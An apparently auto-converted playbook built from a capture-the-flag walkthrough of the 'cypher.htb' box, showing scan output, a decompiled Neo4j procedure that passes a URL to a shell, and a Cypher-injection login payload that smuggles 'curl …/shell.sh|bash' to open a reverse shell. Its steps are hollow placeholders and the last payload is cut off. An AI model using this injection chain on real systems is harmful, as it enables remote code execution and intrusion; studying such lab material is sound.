---
id: challenge-walkthrough-435ac2
name: Walkthrough (fe24df)
description: 1,Recon Seems like nothing interesting here. Page check In this place, /testing would be interesting here. Then we can get the jar file here, we can use jd-gui to decompile it The injection point is here: String[] command = new String[]{"/bin/sh", "-c", "curl -s -o /dev/null --connect-timeout 1 -w %{http_code} " + url}; In summary, the code is used to make an HTTP request and return the HTTP status code, which is a good attack vector for us. Then remember make your own shell.sh and open the netcat to listen the port Finally, we can get the user shell as neo4j 2, shell as graphasm Very luckily,
category: misc
triggers: [walkthrough, encoding, ctf 11]
tools: [curl, netcat, file]
artifacts: [.txt]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-ctf11-6bada2f646c4
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Walkthrough

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-6bada2f646c4.json` (`TECH-623E76625F71B126`)
**Source validation:** `imported`

## When to use

- Walkthrough
- encoding
- CTF 11

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** PORT STATE SERVICE VERSION 22/tcp open ssh OpenSSH 9.6p1 Ubuntu 3ubuntu13.8 (Ubuntu Linux; protocol 2.0) | ssh-hostkey: | 256 be:68:db:82:8e:63:32:45:54:46:b7:08:7b:3b:52:b0 (ECDSA) |_ 256 e5:5b:34:f5:54:43:93:f8:7e:b6:69:4c:ac:d6:3d:23 (ED25519) 80/tcp open http nginx 1.24.0 (Ubuntu) |_http-title: Did not follow redirect to http://cypher.htb/ |_http-server-header: nginx/1.24.0 (Ubuntu) Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

### 2. Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** http://cypher.htb/ [200 OK] Bootstrap, Country[RESERVED][ZZ], HTML5, HTTPServer[Ubuntu Linux][nginx/1.24.0 (Ubuntu)], IP[{target_ip}], JQuery[3.6.1], Script, Title[GRAPH ASM], nginx[1.24.0]

### 3. Documented command 3

Run the documented command 3 and inspect its output. Documented artifact: about [Status: 200, Size: 4986, Words: 1117, Lines: 179, Duration: 26ms] api [Status: 307, Size: 0, Words: 1, Lines: 1, Duration: 43ms] demo [Status: 307, Size: 0, Words: 1, Lines: 1, Duration: 58ms] index [Status: 200, Size: 4562, Words: 1285, Lines: 163, Duration: 30ms] index.html [Status: 200, Size: 4562, Words: 1285, Lines: 163, Duration: 30ms] login [Status: 200, Size: 3671, Words: 863, Lines: 127, Duration: 40ms] testing [Status: 301, Size: 178, Words: 6, Lines: 8, Duration: 28ms]

### 4. Documented command 4

Run the documented command 4 and inspect its output. Documented artifact: public class CustomFunctions { @Procedure(name = "custom.getUrlStatusCode", mode = Mode.READ) @Description("Returns the HTTP status code for the given URL as a string") public Stream getUrlStatusCode(@Name("url") String url) throws Exception { if (!url.toLowerCase().startsWith("http://") && !url.toLowerCase().startsWith("https://")) url = "https://" + url; String[] command = { "/bin/sh", "-c", "curl -s -o /dev/null --connect-timeout 1 -w %{http_code} " + url }; System.out.println("Command: " + Arrays.toString((Object[])command)); Process process = Runtime.getRuntime().exec(command); BufferedReader inputReader = new BufferedReader(new InputStreamReader(process.getInputStream())); BufferedReader errorReader = new BufferedReader(new InputStreamReader(process.getErrorStream())); StringBuilder errorOutput = new StringBuilder(); String line; while ((line = errorReader.readLine()) != null) errorOutput.append(line).appen

### 5. Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** {"username":"admin' return h.value as a UNION CALL custom.getUrlStatusCode(\"cypher.com;curl 10.10.xx.xx/shell.sh|bash;#\") YIELD statusCode AS a RETURN a;//","password":"Password123"}

### 6. Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** POST /api/auth HTTP/1.1 Host: cypher.htb User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0 Accept: */* Accept-Language: en-US,en;q=0.5 Accept-Encoding: gzip, deflate, br Content-Type: application/json X-Requested-With: XMLHttpRequest Content-Length: 29 Origin: http://cypher.htb DNT: 1 Sec-GPC: 1 Connection: close Referer: http://cypher.htb/login Priority: u=0 {"username":"admin' return h.value as a UNION CALL custom.getUrlStatusCode(\"cypher.com;curl {target_ip}/

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
